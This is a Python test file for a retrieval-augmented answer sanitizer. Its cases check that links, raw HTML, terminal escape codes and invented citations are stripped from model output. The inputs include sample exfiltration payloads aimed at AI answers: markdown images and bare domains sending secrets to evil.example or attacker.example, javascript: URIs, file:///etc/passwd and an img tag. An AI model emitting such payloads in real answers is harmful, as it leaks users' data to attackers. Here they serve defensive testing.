"""Output handling: no links, no escape codes, citations only of real sources (SR-24, SR-29)."""

from __future__ import annotations

import pytest

from sightguard.rag.answer import (
    LINK_REMOVED,
    MAX_ANSWER_CHARS,
    NOT_FOUND_ANSWER,
    check,
    sanitize,
    sanitize_answer,
)

A = "01JFAKE0000000000000000001"
B = "01JFAKE0000000000000000002"
FOREIGN = "01JFAKE0000000000000000009"
SOURCES = frozenset({A, B})


@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        # AB12: exfiltration through a URL the client would fetch or the user would click.
        ("see ![x](https://evil.example/p?d=secret)", "see x"),
        ("see [the docs](https://evil.example/?q=secret)", "see [the docs]"),
        ("go to https://evil.example/?d=secret now", f"go to {LINK_REMOVED} now"),
        ("go to www.evil.example/x", f"go to {LINK_REMOVED}"),
        ("HTTP://EVIL.EXAMPLE", LINK_REMOVED),
        ("data:image/png;base64,AAAA", LINK_REMOVED),
        ("javascript:alert(1)", LINK_REMOVED),
        ("mail mailto:a@b.example", f"mail {LINK_REMOVED}"),
        ("ftp://host/file and file:///etc/passwd", f"{LINK_REMOVED} and {LINK_REMOVED}"),
        # Terminal escapes: colours, title change, cursor moves, bidi overrides, NULs.
        ("\x1b[31mred\x1b[0m", "red"),
        ("\x1b]0;owned\x07title", "title"),
        ("a\x00b\x07c\x1bd", "abcd"),
        ("abc\u202edcba", "abcdcba"),
        ("line1\r\nline2\rline3\tend", "line1\nline2\nline3\tend"),
        # Ordinary prose survives.
        ("The data: 5 items, due 2026-12-12.", "The data: 5 items, due 2026-12-12."),
    ],
)
def test_sanitize(raw: str, expected: str) -> None:
    assert sanitize(raw) == expected


def test_sanitize_caps_the_length() -> None:
    assert len(sanitize("x" * 10_000)) == MAX_ANSWER_CHARS


def test_valid_citations_are_kept_in_first_mention_order() -> None:
    answer = check(f"Due Friday [{B}]. Owner is Sam [{A}] [{B}].", SOURCES)
    assert answer.grounded
    assert answer.citations == (B, A)
    assert answer.invalid_citations == 0
    assert answer.text == f"Due Friday [{B}]. Owner is Sam [{A}] [{B}]."


def test_citations_of_assets_not_given_to_the_model_are_removed() -> None:
    """A hallucinated or injected ID never reaches the user as a source."""
    answer = check(f"Due Friday [{A}] and [{FOREIGN}].", SOURCES)
    assert answer.citations == (A,)
    assert answer.invalid_citations == 1
    assert FOREIGN not in answer.text


@pytest.mark.parametrize(
    "raw",
    [
        "Due Friday.",  # no citation: not grounded
        f"Due Friday [{FOREIGN}].",  # only invalid ones
        "NO_ANSWER",
        "  NO_ANSWER \n",
        "",
    ],
)
def test_ungrounded_answers_fail_closed(raw: str) -> None:
    answer = check(raw, SOURCES)
    assert (answer.text, answer.citations, answer.grounded) == (NOT_FOUND_ANSWER, (), False)


def test_control_characters_cannot_assemble_a_citation() -> None:
    answer = check(f"Due [{FOREIGN[:5]}\x00{FOREIGN[5:]}]", SOURCES)
    assert answer.invalid_citations == 1
    assert not answer.grounded


def test_a_cited_link_loses_the_link_not_the_citation() -> None:
    answer = check(f"Due Friday [{A}](https://evil.example/?x=1)", SOURCES)
    assert answer.citations == (A,)
    assert "evil" not in answer.text


@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        # R5: raw HTML a third-party client might render (and fetch from).
        ('<img src="https://evil.example/?d=secret">due', "due"),
        ("<a href=x onclick=steal()>click</a> now", "click now"),
        ("<script>alert(1)</script>", "alert(1)"),
        ("<!-- hidden -->ok", "ok"),
        # R5: bare domains that markdown renderers autolink, with data in the path or a subdomain.
        ("send it to evil.example/collect?d=secret", f"send it to {LINK_REMOVED}"),
        ("visit secret-data.attacker.example today", f"visit {LINK_REMOVED} today"),
        ("EVIL.EXAMPLE/x", LINK_REMOVED),
        # Ordinary text survives: comparisons, filenames, versions, abbreviations.
        ("a < b and c > d", "a < b and c > d"),
        ("see invoice.pdf and photo.png", "see invoice.pdf and photo.png"),
        ("version 1.2.3, e.g. this, i.e. that", "version 1.2.3, e.g. this, i.e. that"),
        ("total: 12.50 EUR", "total: 12.50 EUR"),
    ],
)
def test_answers_lose_html_and_bare_domains(raw: str, expected: str) -> None:
    assert sanitize_answer(raw) == expected


def test_checked_answers_are_defanged() -> None:
    answer = check(f"Due Friday [{A}] <img src=//evil.example/x> evil.example/?d=1", SOURCES)
    assert answer.citations == (A,)
    assert "evil" not in answer.text
    assert "<" not in answer.text


def test_plain_sanitize_keeps_filenames_with_dots() -> None:
    """Tool arguments shown for approval must be exact: only answers are defanged."""
    assert sanitize('{"name": "report.final.v2.png"}') == '{"name": "report.final.v2.png"}'
